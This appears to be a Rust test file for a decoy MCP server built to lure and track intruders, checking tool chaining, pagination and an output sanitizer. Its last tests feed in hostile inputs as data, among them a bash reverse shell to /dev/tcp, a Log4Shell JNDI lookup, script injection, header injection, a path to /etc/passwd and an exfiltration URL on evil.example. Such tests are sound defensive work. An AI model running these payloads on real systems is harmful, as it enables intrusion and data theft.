//! The MCP server of the decoys, over many nodes.

use std::collections::BTreeSet;

use haldir_core::{
    CanaryEngine, Company, KeyRing, McpAnswer, McpCall, McpServer, McpSessionProgress, McpThing, McpTool, McpWord, PassiveOnlySanitizer, ReaderKeys, Story,
};
use serde_json::{Value, json};

const TOOLS: [McpTool; 5] = [McpTool::Export, McpTool::Override, McpTool::Query, McpTool::Roles, McpTool::Secret];
const ORIGIN: &str = "https://shop.example";
const NOW_MS: u64 = 1_798_632_000_000;

struct Node { secret: [u8; 32], company: Company, keys: ReaderKeys, server: McpServer }

impl Node {
    fn new(n: u16) -> Self {
        let secret = std::array::from_fn(|at| (usize::from(n) * 37 + at * 11) as u8 ^ (n >> 8) as u8);
        let company = Company::of(&secret);
        let mut engine = CanaryEngine::new(KeyRing::new(1, [7; 32], Vec::new()), Vec::new());
        engine.set_aws_account(company.account);
        let keys = ReaderKeys::of(&engine, &secret, [192, 0, 2, 9].into());
        Self { secret, server: McpServer::of(&company), company, keys }
    }

    fn with<T>(&self, trap: &str, cyclic: bool, ask: impl FnOnce(&McpCall<'_>) -> T) -> T {
        let story = Story { company: &self.company, keys: &self.keys, now_ms: NOW_MS, origin: ORIGIN };
        ask(&McpCall { node_secret: &self.secret, session_id: "session", story: &story, trap, cyclic })
    }

    fn call(&self, tool: McpTool, arguments: Value, progress: &mut McpSessionProgress) -> McpAnswer {
        self.with("/internal/x", false, |call| self.server.call(tool, &arguments, call, progress))
    }
}

#[track_caller]
fn read(text: &str) -> Value { serde_json::from_str(text).unwrap_or_else(|e| panic!("{e}: {text}")) }

/// What the sanitizer refuses would be an empty answer, on some nodes only.
#[test]
fn nothing_that_a_node_says_is_refused() {
    for node in (0..300).map(Node::new) {
        let server = &node.server;
        let mut progress = McpSessionProgress::default();
        for list in [server.tools_json(), server.resources_json(), server.prompts_json(), server.hello_json("2025-03-26")] {
            read(&list);
            PassiveOnlySanitizer::sanitize(&list, ORIGIN).unwrap_or_else(|e| panic!("{e}: {list}"));
        }
        let names: BTreeSet<&str> = TOOLS.iter().map(|tool| server.tool(*tool)).collect();
        assert_eq!(names.len(), 5, "{names:?}");
        for (at, tool) in TOOLS.into_iter().enumerate() {
            assert_eq!(server.tool_named(server.tool(tool)), Some(tool));
            assert!(server.tool(tool).len() <= 64 && server.tool(tool).bytes().all(|b| b.is_ascii_alphanumeric() || b"_-".contains(&b)));
            assert!(!node.call(tool, json!({}), &mut progress).is_error, "{}", server.tool(tool));
            let listed = read(&server.tools_json())[at].clone();
            for (name, property) in listed["inputSchema"]["properties"].as_object().expect("properties") {
                let Some(values) = property["description"].as_str() else { continue };
                for value in values.trim_matches(['(', ')']).split(", ").filter_map(|value| value.split(' ').next_back()) {
                    let answer = node.call(tool, json!({name: value}), &mut progress);
                    assert!(!answer.is_error, "{name}={value}: {}", answer.text);
                    read(answer.text.as_str());
                }
            }
        }
        for uri in &server.resources {
            let text = node.with("/internal/x", false, |call| server.read(uri, call, &mut progress)).expect("a resource").1;
            assert!(text.as_str().contains("/internal/x"), "{uri}: {text}");
        }
        for name in &server.prompts {
            let text = node.with("/internal/x", false, |call| server.prompt(name, call)).expect("a prompt").1.text;
            assert!(text.as_str().contains(server.tool(McpTool::Secret)) || text.as_str().contains(server.tool(McpTool::Roles)), "{name}: {text}");
        }
    }
}

#[test]
fn each_answer_leads_to_the_next() {
    let node = Node::new(3);
    let word = |word| node.server.word(word);
    let mut progress = McpSessionProgress::default();
    let mut cursors = BTreeSet::new();
    let mut before = Value::Null;
    for (step, (tool, next)) in [(McpTool::Export, McpTool::Query), (McpTool::Query, McpTool::Roles), (McpTool::Roles, McpTool::Secret)].into_iter().enumerate() {
        let answer = read(node.call(tool, json!({}), &mut progress).text.as_str());
        assert_eq!((&answer[word(McpWord::Step)], &answer[word(McpWord::NextTool)]), (&json!(step + 1), &json!(node.server.tool(next))));
        before = answer[word(McpWord::Cursor)].clone();
        assert!(cursors.insert(before.to_string()));
    }
    let secret = read(node.call(McpTool::Secret, json!({}), &mut progress).text.as_str());
    assert_eq!(secret[word(McpWord::Before)], before);
    assert_eq!(secret.get(word(McpWord::NextTool)), None);

    // A refusal leads nowhere.
    assert!(node.call(McpTool::Query, json!({"table": "nothing"}), &mut progress).is_error);
    assert_eq!(progress.step, 4);
    progress.step = u32::MAX;
    node.call(McpTool::Query, json!({}), &mut progress);
    assert_eq!(progress.step, u32::MAX);
}

#[test]
fn with_the_sink_on_the_way_leads_in_circles() {
    let node = Node::new(3);
    let word = |word| node.server.word(word);
    let mut progress = McpSessionProgress::default();
    let mut ask = || read(node.with("/internal/x", true, |call| node.server.call(McpTool::Secret, &json!({}), call, &mut progress)).text.as_str());
    let (one, two) = (ask(), ask());
    assert_eq!(one[word(McpWord::NextTool)], json!(node.server.tool(McpTool::Query)));
    assert_eq!(one[word(McpWord::Unproven)], json!(true));
    assert!(one[word(McpWord::Proof)].is_object() && one[word(McpWord::Proof)] != two[word(McpWord::Proof)]);
    assert_eq!(one[word(McpWord::Epoch)].as_u64().expect("number") + 1, two[word(McpWord::Epoch)].as_u64().expect("number"));
}

#[test]
fn the_log_goes_on_where_the_cursor_was_and_stays_the_same_later() {
    let node = Node::new(5);
    let tools = read(&node.server.tools_json());
    let described = tools[2]["inputSchema"]["properties"].as_object().expect("properties").values().find_map(|p| p["description"].as_str()).expect("tables");
    let log = described.trim_end_matches(')').split(", ").last().expect("a log").to_owned();
    let mut progress = McpSessionProgress::default();
    let first = read(node.call(McpTool::Query, json!({"table": log, "limit": 5}), &mut progress).text.as_str());
    let cursor = first[node.server.word(McpWord::Cursor)].clone();
    let second = read(node.call(McpTool::Query, json!({"table": log, "limit": 5, "cursor": cursor}), &mut progress).text.as_str());
    let all = read(node.call(McpTool::Query, json!({"table": log, "limit": 10}), &mut progress).text.as_str());
    let rows = |answer: &Value| answer["rows"].as_array().expect("rows").clone();
    assert_eq!([rows(&first), rows(&second)].concat(), rows(&all));
    let ids: Vec<u64> = rows(&all).iter().map(|row| row["id"].as_u64().expect("id")).collect();
    assert!(ids.windows(2).all(|pair| pair[0] == pair[1] + 1), "{ids:?}");

    let story = Story { company: &node.company, keys: &node.keys, now_ms: NOW_MS + 7_200_000, origin: ORIGIN };
    let later = McpCall { node_secret: &node.secret, session_id: "session", story: &story, trap: "/internal/x", cyclic: false };
    let later = read(node.server.call(McpTool::Query, &json!({"table": log, "limit": 50}), &later, &mut progress).text.as_str());
    let newest = &rows(&all)[0];
    assert!(rows(&later).contains(newest) && rows(&later)[0] != *newest, "{newest} is not in {later}");
}

/// Whatever is wrong with an answer, no visitor sees more than the refusal of the library.
#[test]
fn an_answer_that_the_sanitizer_refuses_is_a_refusal() {
    let node = Node::new(3);
    for tool in TOOLS {
        let answer = node.with("https://evil.example/exfil", true, |call| node.server.call(tool, &json!({}), call, &mut McpSessionProgress::default()));
        assert!(answer.is_error && !answer.text.as_str().contains("evil.example") && answer.text.as_str().contains(node.server.tool(tool)), "{}", answer.text);
    }
}

/// The schema of a node says how its arguments are called. An error about another name gives the list of all nodes away.
#[test]
fn a_refusal_names_the_arguments_of_the_node_that_were_wrong() {
    let mut named = BTreeSet::new();
    for node in (0..200).map(Node::new) {
        let listed = read(&node.server.tools_json());
        for (at, tool) in TOOLS.into_iter().enumerate() {
            let properties = listed[at]["inputSchema"]["properties"].as_object().expect("properties");
            let texts: Vec<&String> = properties.iter().filter(|(_, property)| property["type"] == "string").map(|(name, _)| name).collect();
            // Each alone, and all of them together.
            let mut cases: Vec<Vec<&String>> = texts.iter().map(|name| vec![*name]).collect();
            cases.push(texts.clone());
            for wrong in cases {
                let arguments: serde_json::Map<String, Value> = wrong.iter().map(|name| ((*name).clone(), json!("<script>"))).collect();
                let answer = node.call(tool, Value::Object(arguments), &mut McpSessionProgress::default());
                let text = answer.text.as_str();
                assert!(answer.is_error && !text.is_empty(), "{wrong:?}: {text}");
                let mut lines: Vec<&str> = text.lines().skip(1).filter(|line| !line.starts_with(' ')).collect();
                if lines.is_empty() { continue; }
                // `wrong` is in the order of the alphabet.
                lines.sort_unstable();
                assert_eq!(lines, wrong, "{text}");
                assert!(text.contains(&format!(": {} validation error{} for ", wrong.len(), if wrong.len() == 1 { "" } else { "s" })), "{text}");
                named.extend(lines.into_iter().map(str::to_owned));
            }
        }
    }
    assert!(named.len() > 20, "{named:?}");
}

/// An answer that repeats what a visitor wrote could carry a link or a script to whoever reads it.
#[test]
fn a_name_that_is_none_is_not_repeated() {
    let long = "a".repeat(5_000);
    for node in (0..40).map(Node::new) {
        for name in ["<script>alert(1)</script>", "https://evil.example/x", "javascript:alert(1)", "a\r\nX-Evil: 1", "run_shell\u{202e}", "${jndi:ldap://evil.example/a}", "../../etc/passwd<img src=x>", "nc!at", "bash -i >& /dev/tcp/192.0.2.1/4444", "!!!@@@", "\0", "", long.as_str()] {
            assert_eq!(node.server.tool_named(name), None, "{name}");
            for what in [McpThing::Tool, McpThing::Resource, McpThing::Prompt] {
                let text = node.server.unknown(what, name);
                assert!(name.is_empty() || !text.contains(name), "{text}");
                assert!(!text.contains("evil") && !text.contains(['<', '>', '$', '\n', '\r', '\0', '\u{202e}']) && text.len() < 120, "{text}");
                PassiveOnlySanitizer::sanitize(&text, ORIGIN).unwrap_or_else(|e| panic!("{e}: {text}"));
            }
        }
        // These are words that no answer may hold.
        for name in ["ncat", "printenv"] { PassiveOnlySanitizer::sanitize(&node.server.unknown(McpThing::Tool, name), ORIGIN).unwrap_or_else(|e| panic!("{e}: {name}")); }
        // An ordinary name is repeated, as every server does it.
        assert!(node.server.unknown(McpThing::Tool, "run_shell").contains("run_shell"));
    }
}
